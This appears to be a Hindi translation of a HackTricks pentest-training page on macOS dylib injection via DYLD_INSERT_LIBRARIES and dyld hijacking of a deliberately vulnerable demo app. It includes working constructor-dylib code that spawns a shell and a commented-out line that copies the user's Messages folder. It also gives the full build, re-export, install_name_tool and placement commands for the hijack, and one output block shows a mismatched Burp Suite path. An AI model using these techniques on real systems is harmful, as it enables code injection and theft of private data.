# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>macOS Dyld हाइजैकिंग और DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-का-basic-example"></span><span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>DYLD_INSERT_LIBRARIES का बुनियादी उदाहरण

शेल निष्पादित करने के लिए **इंजेक्ट की जाने वाली लाइब्रेरी** :

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

हमला करने के लिए बाइनरी:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="dyld-hijacking-का-उदाहरण"></span><span class="translation-source-anchor" id="dyld-hijacking-example"></span>Dyld हाइजैकिंग का उदाहरण

लक्षित असुरक्षित बाइनरी `/Applications/VulnDyld.app/Contents/Resources/lib/binary` है।

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

पिछली जानकारी से हमें पता है कि यह **लोड की गई लाइब्रेरियों के हस्ताक्षर की जाँच नहीं करती** और **यहाँ से लाइब्रेरी लोड करने की कोशिश करती है**:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

हालाँकि, पहली वाली मौजूद नहीं है:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

इसलिए, इसे हाइजैक करना संभव है! एक ऐसी लाइब्रेरी बनाएँ जो **मनमाना कोड निष्पादित करे और वैध लाइब्रेरी की तरह ही कार्यक्षमताएँ निर्यात करे** , उसे री-एक्सपोर्ट करके। और इसे अपेक्षित संस्करणों के साथ कंपाइल करना न भूलें:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

इसे कंपाइल करें:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

लाइब्रेरी में बनाया गया री-एक्सपोर्ट पाथ लोडर के सापेक्ष है। आइए इसे निर्यात की जाने वाली लाइब्रेरी के निरपेक्ष पाथ में बदलें:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

आख़िर में, बस इसे **हाइजैक की गई जगह** पर कॉपी करें:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

और बाइनरी को **निष्पादित** करें तथा जाँचें कि **लाइब्रेरी लोड हुई**:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> टेलीग्राम की कैमरा अनुमतियों का दुरुपयोग करने के लिए इस असुरक्षा का फ़ायदा कैसे उठाया जाए, इस पर एक अच्छा लेख [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup> में मिल सकता है।

## <span class="translation-source-anchor" id="bigger-scale"></span>बड़े पैमाने पर

अगर आप अप्रत्याशित बाइनरी में लाइब्रेरियाँ इंजेक्ट करने की योजना बना रहे हैं, तो यह पता लगाने के लिए इवेंट संदेश देख सकते हैं कि किसी प्रक्रिया के अंदर लाइब्रेरी कब लोड होती है (इस मामले में printf और `/bin/bash` का निष्पादन हटा दें)।

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [CVE-2023-26818 - macOS में Telegram के ज़रिए TCC को बायपास करना](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
